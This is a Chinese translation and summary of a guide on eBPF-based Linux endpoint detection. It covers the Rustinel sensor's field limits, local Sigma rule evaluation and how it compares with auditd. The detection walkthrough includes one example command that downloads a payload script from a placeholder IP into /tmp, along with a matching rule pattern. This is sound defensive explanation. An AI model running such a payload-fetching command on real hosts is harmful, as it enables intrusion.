# eBPF 用于 Linux 端点检测：实践说明翻译与总结

> 原文：[eBPF for Linux Endpoint Detection: A Practical Guide](https://rustinel.io/blog/ebpf-linux-endpoint-detection/)
> 原文更新：2026 年 9 月
> 翻译与总结：2026-11-13
> 归类：`edr` / 平台遥测
> 说明：同文前半写「出站和入站」，局限性小节改成只有出站 `connect()`。下面按小节分别记录，不把前半的 inbound 当成传感器事实。

## 一、这篇在说什么

这篇解释 eBPF 怎样为 Linux 端点检测提供遥测，传感器能看见什么、看不见什么，以及内核事件怎样变成可移植的 Sigma 检测。后半用 Rustinel 的钩子约束把抽象限制写成具体数字。

## 二、eBPF 在这里指什么

eBPF 允许程序在内核里安全运行，不改内核源码，也不加载传统内核模块。程序用受限的 C 子集写成，编译成字节码，加载前过内核验证器。验证器拒绝就不加载。这是它能放进不能崩溃的生产内核的原因。

它从包过滤长成通用的内核可观测层：网络（XDP、tc）、性能（perf）、安全监控、端点遥测。文中点名 Cilium、Falco、Tetragon、Pixie。

对安全团队，价值是看见进程创建、系统调用、网络连接和文件操作，而不给内核打补丁，也不承担传统内核模块的稳定性风险。

## 三、相对 auditd 和内核模块，作者列出的变化

- 钩 `exec`，看到每个进程启动的命令行、环境和父进程上下文
- 钩 `connect`、`accept` 和套接字操作，跟踪出入站 TCP/UDP
- 钩 `open`、`read`、`write`、`unlink`，看敏感路径上的文件操作
- DNS 能看见多少，取决于钩在 DNS 客户端库、原始套接字，还是内核网络栈
- 程序跑在宿主机内核，不必改容器镜像或运行时
- 运行时加载和卸载，没有传统模块的内核 ABI 脆弱性

「钩 accept、钩 read」是这一节的一般能力，不是 Rustinel 的钩子表。Rustinel 的文件钩子在平台页是 `openat`、`unlinkat`、`renameat`，没有把 `read` 列进去。

## 四、传感器的分工

```mermaid
flowchart LR
  EV["进程启动 / 连接 / 写文件"] --> BPF["内核内 eBPF<br/>只抓原始数据，尽快送出"]
  BPF --> RING["ring buffer 或 perf event ring"]
  RING --> US["用户态 Agent<br/>归一化、规则、输出格式"]
  US --> RULE["Sigma / YARA / IOC"]
  RULE --> ALERT["命中则 ECS NDJSON"]
  ALERT --> SINK["SIEM、日志或本地文件"]
```

内核侧做最少的事。检测逻辑放不进内核程序：验证器限制程序复杂度和执行路径。规则在用户态，便于写、测和更新。

## 五、文中对 Rustinel 的能力描述，以及同文的修正

能力列表写：

- 每次 `execve`：命令行、PID、父 PID、用户
- 出入站 TCP/UDP，带进程归因
- 被监视路径上的创建、写入、删除
- UDP 53 明文 DNS，带进程归因

局限性小节把网络改成：**只有出站 `connect()`**。每条事件 `Initiated: true`，入站缺失。`SourceIp` 和 `SourcePort` 报缺失，绝不报 `0.0.0.0`，因为系统调用不携带它们，事后重建可能指错套接字。

读这篇时以局限性小节为准理解「作者承认的缺口」。能力列表里的 inbound 与 2026-10 Linux 专文不一致，也与规则库「1.6.0 fexit 上报 accepted connection」不一致。三处不能合成一个事实。

归一化之后，Sigma、YARA、IOC 在数据离开主机之前于本地评估。本地评估意味着 SIEM 连通性不好时检测仍能响，逻辑在规则文件里，不在专有云服务里。

## 六、一般性约束，和 Rustinel 上的具体样子

一般约束：

- 传感器只看见挂钩的系统调用和内核函数。
- 辅助函数和特性随内核版本变。用 CO-RE、BTF 的传感器通常要 5.8+。
- 验证器不允许把复杂检测放进内核程序。
- DNS：大多数应用经 glibc `getaddrinfo` 解析。钩内核网络栈看见的是报文；钩库看见的是查询。两种都不覆盖全部场景。
- 内核网络层看见的是包，不是 TLS 的应用层明文。要看 TLS 内容得在加密前挂钩，例如对 OpenSSL 做 uprobe，复杂度上去。
- 生产上要处理 ring 大小、丢事件和过载降级。过载丢事件就是检测缺口。

落到 Rustinel Linux 传感器上的具体条目：

| 项 | 行为 |
|----|------|
| 网络 | 只有出站 `connect()`。`Initiated` 恒为 true。源地址和源端口缺失，不填 0 |
| 内核捕获的 argv | 总共 512 字节，最多 32 个参数，每个参数 127 字节。超出则标记截断。进程还活着时，加载器优先读 `/proc/<pid>/cmdline` |
| 路径 | 原始映像回退路径 255 字节，文件路径 511 字节，从末尾截。`endswith` 和扩展名指标因此失效 |
| `User` | real UID，不是 effective UID。setuid-root 被报成非特权调用者，`User: 'root'` 漏掉它 |
| `Protocol` | 传感器启动前创建的套接字、`fork` 继承的、经 `SCM_RIGHTS` 收到的，这个字段缺失。缺失是故意的：以前固定填 `tcp`，结果 UDP 流量也匹配，而 `Protocol: 'udp'` 永远不匹配 |

作者把模式总结成：好的传感器宁可字段缺失，也不填一个看起来合理的默认值。伪造的值会产生无法解释的误报。代价是，对着「会填默认值的传感器」写的规则，在这里行为不同。

## 七、一条检测怎么走完

1. 进程启动：`curl http://192.0.2.100/payload.sh -o /tmp/payload.sh`
2. eBPF 传感器观察到 `execve`，带上进程上下文
3. 用户态归一化：进程名、命令行、PID、父进程、时间
4. Sigma 匹配：进程名 `curl`，命令行含 `/tmp/`，目的不在允许列表（这是文中的规则意图描述，不是贴出的 YAML）
5. 发出 ECS NDJSON：`event.provider: ebpf`，`image_source: proc`，`user.name: www-data`，父进程 bash

告警可以直接进 Elasticsearch、Kafka 或本地 NDJSON，因为模式是 ECS。

## 八、eBPF 和 auditd

作者不把两者写成互斥：

- auditd 基于系统调用，工具链成熟（ausearch、aureport、go-audit）；eBPF 更新，但更灵活。
- auditd 的事件来自独立于 eBPF 的内核审计子系统；eBPF 可以挂到特定函数，上下文更细。
- eBPF 把网络事件和发起进程关联起来更自然。
- 在 eBPF 特性不可用的老内核上，auditd 更稳。

测量：248 条 SigmaHQ Linux 规则里，不能在这个 eBPF 传感器上开火的 65 条中有 **54 条是 auditd 规则**，选择子是 `type`、`a0` 到 `a4`、`exe`、`syscall`。那是另一套字段模型。额外的内核钩子解不开它们。

推论：模块加载、ptrace、`accept()` 和 TCP DNS——路线图上直觉会优先做的特性——对这份语料的解锁数是 **0**。

因此作者建议成熟的 Linux 安全栈可以同时用 auditd（系统调用审计和合规）和 eBPF 传感器（本地规则、ECS 输出）。这是架构建议，不是说两者事件可以无成本对齐成同一条 Sigma。

## 九、一句话

eBPF 端点传感器的检测逻辑在用户态，内核程序只负责把原始事件送出来。Rustinel 公开的具体约束是：argv 512/32/127、路径从末尾截断、`User` 为 real UID、未知协议宁缺勿填 `tcp`。网络方向在这篇内部就不一致，出站 `connect()` 是局限性小节的说法。
